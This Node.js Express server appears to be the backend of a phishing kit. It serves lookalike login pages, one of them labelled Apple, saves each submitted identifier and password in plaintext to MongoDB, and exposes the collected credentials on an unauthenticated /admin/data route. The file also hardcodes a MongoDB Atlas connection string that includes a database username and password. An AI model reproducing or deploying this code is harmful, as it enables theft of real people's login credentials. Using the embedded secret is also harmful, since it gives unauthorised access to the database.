const express = require('express');
const fs = require('fs');
const path = require('path');
const bodyParser = require('body-parser');
const mongoose = require('mongoose');

const app = express();
const PORT = process.env.PORT || 3000;

// ------------------------------
// 🔗 CONNECT TO MONGODB ATLAS (FIXED FOR MONGOOSE V7+)
// ------------------------------
mongoose.connect(
  "mongodb+srv://nelsoniwinosa54_db_user:CDPHKsGbfYl2UcUH@cluster0.k8apeub.mongodb.net/loginSystem?retryWrites=true&w=majority"
)
.then(() => {
  console.log("MongoDB Connected Successfully");
})
.catch((err) => {
  console.error("MongoDB Connection Error:", err.message);
});

// ------------------------------
// 📌 DEFINE MONGOOSE MODEL
// ------------------------------
const SubmissionSchema = new mongoose.Schema({
    identifier: String,
    password: String,
    timestamp: String
});

const Submission = mongoose.model("Submission", SubmissionSchema);

// Serve static files
app.use(express.static(__dirname));
app.use(bodyParser.json());

// Function to get main login page
function getMainLoginPage() {
    const beachPath = path.join(__dirname, 'beach-login.html');
    const phonePath = path.join(__dirname, 'phone-login.html');

    if (fs.existsSync(beachPath)) return 'beach-login.html';
    if (fs.existsSync(phonePath)) return 'phone-login.html';

    return null;
}

// Routes
app.get('/', (req, res) => {
    const mainPage = getMainLoginPage();
    if (mainPage) {
        res.sendFile(path.join(__dirname, mainPage));
    } else {
        res.status(404).send('No login page found.');
    }
});

app.get('/apple', (req, res) => {
    const applePath = path.join(__dirname, 'apple-login.html');
    if (fs.existsSync(applePath)) {
        res.sendFile(applePath);
    } else {
        res.status(404).send('Apple login page not found.');
    }
});

app.get('/admin', (req, res) => {
    const filePath = path.join(__dirname, 'admin.html');
    if (fs.existsSync(filePath)) {
        res.sendFile(filePath);
    } else {
        res.status(404).send('Admin page not found.');
    }
});

// -------------------------------------
// 📌 SAVE FORM SUBMISSION TO MONGODB
// -------------------------------------
app.post('/submit', async (req, res) => {
    const { identifier, password } = req.body;

    if (!identifier) {
        return res.json({ success: false, message: 'Identifier required.' });
    }

    const submission = new Submission({
        identifier,
        password: password || '',
        timestamp: new Date().toISOString()
    });

    await submission.save();

    res.json({ success: true });
});

// -------------------------------------
// 📌 ADMIN GET DATA FROM MONGODB
// -------------------------------------
app.get('/admin/data', async (req, res) => {
    const submissions = await Submission.find().sort({ _id: -1 });
    res.json(submissions);
});

// Start server
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
